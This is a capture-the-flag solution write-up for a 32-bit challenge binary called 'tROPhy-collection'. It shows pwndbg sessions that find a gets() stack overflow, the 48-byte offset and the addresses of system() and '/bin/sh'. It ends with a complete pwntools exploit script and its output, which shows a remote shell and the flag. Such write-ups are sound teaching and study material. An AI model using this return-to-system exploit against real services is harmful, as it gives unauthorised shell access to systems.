# Solution

The name hints at ROP (**R**eturn **O**riented **P**rogramming). There are lots of good resources online covering the basics (and intricacies!) of ROP, [this](https://ctf101.org/binary-exploitation/return-oriented-programming/) could be a good starting point. A key part of this challenge is that we are given a `"/bin/sh\x00"` null-terminated string at the end of the program's welcome message!

Peeking at `vuln.c`, we can see a `gets` call - this is the main vulnerability in the program (gcc will warn against this if you try to compile this!).

It's also important to note that the binary is compiled as 32-bit intel (x86), so function arguments are stored on the stack.
Then we can overflow the buffer passed to `gets` and gain control of the return pointer as well as arguments passed to functions after the gets() call.

So our plan will be:
1. Get control of the return pointer
2. Jump to the `system` call in `print_trophies` with the address to `"/bin/sh\x00"`
3. Pop a shell and `cat` the flag!
4. Profit! 🥳

First lets chuck in a De Brujin sequence to work out how much padding our payload will need. I'm going to use pwndbg to do this.

```
$ pwndbg vuln
Reading symbols from vuln...
[...]
pwndbg> disas update_name 
Dump of assembler code for function update_name:
   0x080492ae <+0>:	push   ebp
   [...]
   0x080492d8 <+42>:	push   eax
   0x080492d9 <+43>:	call   0x8049060 <gets@plt> <--- our gets call!
   0x080492de <+48>:	add    esp,0x10
   [...]
   0x08049343 <+149>:	leave
   0x08049344 <+150>:	ret
End of assembler dump.
pwndbg> b *update_name+150 <--- set a breakpoint before we leave the function so we can see where we are about to jump to.
Breakpoint 1 at 0x8049344
pwndbg> r
Starting program: /home/justjay/Documents/pecan25/disorientation/tROPhy-collection/vuln 
warning: Unable to find libthread_db matching inferior's thread library, thread debugging will not be available.
---------tROPhy-collection---------
eTrophy v0.0.5 (32 bit)

Changelog:
- Fixed typo in welcome message
- Fixed issue that allowed bad actors to get /bin/sh


Options:
  1: Display trophies
  2: Update name
  3: Exit

> 2
New name (up to 32 chars):
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa

Breakpoint 1, 0x08049344 in update_name ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]─────────────────────────────────────────────────────────────────
 EAX  0
 EBX  0x6161616b ('kaaa')
 ECX  0x804d010 ◂— 0
 EDX  0x13
 EDI  0xf7ffcb80 (_rtld_global_ro) ◂— 0
 ESI  0x804bf00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x80491c0 (__do_global_dtors_aux) ◂— endbr32 
 EBP  0x6161616c ('laaa')
 ESP  0xffffd25c ◂— 'maaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa'
 EIP  0x8049344 (update_name+150) ◂— ret 
───────────────────────────────────────────────────────────────────────────[ DISASM / i386 / set emulate on ]───────────────────────────────────────────────────────────────────────────
 ► 0x8049344 <update_name+150>    ret                                <0x6161616d> <----- ascii "aaam"
```
So when inputting "aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaan...", we end up trying to jump to the instruction "aaam", i.e. we need 48 bytes of padding.

Now using pwndbg again we can note the address of the `system` call in `print_trophies`.
```
pwndbg> disas print_trophies 
Dump of assembler code for function print_trophies:
   0x0804925f <+0>:	push   ebp
   [...]
   0x0804929f <+64>:	push   eax
   0x080492a0 <+65>:	call   0x80490b0 <system@plt> <---- Here it is!
   0x080492a5 <+70>:	add    esp,0x10
   0x080492a8 <+73>:	nop
   0x080492a9 <+74>:	mov    ebx,DWORD PTR [ebp-0x4]
   0x080492ac <+77>:	leave
   0x080492ad <+78>:	ret
End of assembler dump.
```
So the instruction at `0x080492a0` is a call to `system@plt`, with the argument presumed to be the next item on the stack.\
Then to pop a shell we just need a "/bin/sh" string! There are ways of trying to get this by leaking the base addresses of dynamically loaded libraries, but we are lucky enough to have it in the compiled binary! If we have a peak at the .rodata file, we can see where the welcome message is stored in memory:
```
pwndbg> info files
Symbols from "/home/justjay/Documents/pecan25/disorientation/tROPhy-collection/vuln".
Native process:
	Using the running image of child process 5032.
	While running this, GDB does not access memory from...
Local exec file:
	`/home/justjay/Documents/pecan25/disorientation/tROPhy-collection/vuln', file type elf32-i386.
	Entry point: 0x80490f0
	0x08048194 - 0x080481a7 is .interp
	[...]
	0x08049424 - 0x08049438 is .fini
	0x0804a000 - 0x0804a1a2 is .rodata <---- here's where static strings are usually stored!
	0x0804a1a4 - 0x0804a1e8 is .eh_frame_hdr
  [...]
pwndbg> x/s 0x0804a000
0x804a000 <_fp_hw>:	"\003"
pwndbg> x/10s 0x0804a000
0x804a000 <_fp_hw>:	"\003"
0x804a002 <_fp_hw+2>:	""
0x804a003 <_fp_hw+3>:	""
0x804a004 <_IO_stdin_used>:	"\001"
0x804a006 <_IO_stdin_used+2>:	"\002"
0x804a008:	"config.txt"
0x804a013:	""
0x804a014:	"---------tROPhy-collection---------\neTrophy v0.0.5 (32 bit)\n\nChangelog:\n- Fixed typo in welcome message\n- Fixed issue that allowed bad actors to get /bin/sh"
0x804a0b1:	""
0x804a0b2:	""
pwndbg> 
```
Note that reading a null-terminated string from memeory address 0x804a0a9 gives a "/bin/sh" string.
```
pwndbg> x/s 0x804a0a9
0x804a0a9:	"/bin/sh"
```

So now we have the following payload:
```
(48 bytes padding) + (address of call to system) + (address of "/bin/sh").
```
This is implemented in `solve.py`.
```python
from pwn import *

payload = b"A" * 48             # 48 bytes of padding
payload += p32(0x080492a0)      # location of system() call
payload += p32(0x0804a0a9)      # location of "/bin/sh" string

p = remote("localhost", 1346) # This won't be localhost in the actual challenge.

print(p.recvuntil(b"> "))
p.sendline(b"2")
print(p.recvuntil(b":\n"))
p.sendline(payload)
p.interactive()
```

Running this gives us a shell, which we can use to get the flag.

```
$ python3 solve.py 
[+] Opening connection to localhost on port 1346: Done
b'---------tROPhy-collection---------\neTrophy v0.0.5 (32 bit)\n\nChangelog:\n- Fixed typo in welcome message\n- Fixed issue that allowed bad actors to get /bin/sh\n\n\nOptions:\n  1: Display trophies\n  2: Update name\n  3: Exit\n\n> '
b'New name (up to 32 chars):\n'
[*] Switching to interactive mode
$ ls
config.txt  flag.txt  trophies    vuln
$ cat flag.txt
disorientation{st0p_ROP_4nd_r011!}
$  
```
